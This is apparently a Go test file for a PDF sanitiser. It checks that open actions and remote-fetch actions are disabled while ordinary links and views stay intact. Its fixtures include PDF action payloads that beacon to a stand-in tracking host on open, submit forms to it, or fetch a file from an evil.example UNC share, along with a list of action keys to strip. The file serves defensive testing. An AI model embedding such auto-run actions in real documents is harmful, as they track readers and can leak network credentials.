package shield

import (
	"bytes"
	"strings"
	"testing"
)

// F5: actions that run when the PDF opens, or that fetch a file from
// elsewhere, are switched off. Nothing else changes, so offsets stay right.
func TestR1PDFOpenActions(t *testing.T) {
	for name, act := range map[string]string{
		"uri beacon":    `<</S/URI/URI(http://track.example/opened)>>`,
		"remote thread": `<</S/Thread/F<</FS/URL/F(http://track.example/t.pdf)>>/D 0>>`,
		"goto then uri": `<</S/GoTo/D[3 0 R/Fit]/Next<</S/URI/URI(http://track.example/n)>>>>`,
		"named":         `<</S/Named/N/Print>>`,
		"remote goto":   `<</S/GoToR/F(\\\\evil.example\\share\\a.pdf)/D[0/Fit]>>`,
		"submit form":   `<</S/SubmitForm/F<</FS/URL/F(http://track.example/f)>>>>`,
	} {
		in := jsPDF("", act)
		_, got, r := one(t, "a.pdf", "application/pdf", in)
		if len(got) != len(in) || !r.Lossy() || r.Active == 0 {
			t.Errorf("%s: not switched off: %+v", name, r.Notes)
			continue
		}
		// The open action and the remote file are gone; the text of the
		// address may stay, it is only a string.
		for _, bad := range []string{"/OpenAction", "/FS/URL", "/S/Thread", "/GoToR", "/SubmitForm"} {
			if bytes.Contains(got, []byte(bad)) {
				t.Errorf("%s: %s still there", name, bad)
			}
		}
	}
	// The same open action written straight into the catalog.
	in := []byte(strings.Replace(string(jsPDF("", "<</Type/Font>>")), "/OpenAction 4 0 R", "/OpenAction<</S/URI/URI(http://track.example/o)>>", 1))
	if _, got, r := one(t, "b.pdf", "application/pdf", in); bytes.Contains(got, []byte("/OpenAction")) || !r.Lossy() {
		t.Errorf("inline open action kept: %+v", r.Notes)
	}
}

// Ordinary PDFs: a view to open at, a GoTo action, and links a person
// clicks stay as they are, with no note.
func TestR1PDFOrdinaryActionsStay(t *testing.T) {
	for name, act := range map[string]string{
		"goto": `<</S/GoTo/D[3 0 R/FitH 792]>>`,
		"view": `[3 0 R/XYZ 0 792 0]`,
	} {
		in := jsPDF("", act)
		if _, got, r := one(t, "a.pdf", "application/pdf", in); !bytes.Equal(got, in) || len(r.Notes) != 0 {
			t.Errorf("%s: changed: %+v", name, r.Notes)
		}
	}
	link := strings.Replace(string(jsPDF("", "<</Type/Annot/Subtype/Link/Rect[0 0 100 20]/A<</S/URI/URI(https://example.com/)>>>>")), "/OpenAction 4 0 R", "/OpenAction[3 0 R/Fit]", 1)
	link = strings.Replace(link, "/MediaBox[0 0 612 792]", "/MediaBox[0 0 612 792]/Annots[4 0 R]", 1)
	thread := strings.Replace(string(jsPDF("", "<</Type/Thread/F 3 0 R/I<</Title(Story)>>>>")), "/OpenAction 4 0 R", "/Threads[4 0 R]", 1)
	for name, in := range map[string]string{"link": link, "article thread": thread} {
		if _, got, r := one(t, "a.pdf", "application/pdf", []byte(in)); string(got) != in || len(r.Notes) != 0 {
			t.Errorf("%s: changed: %+v", name, r.Notes)
		}
	}
}
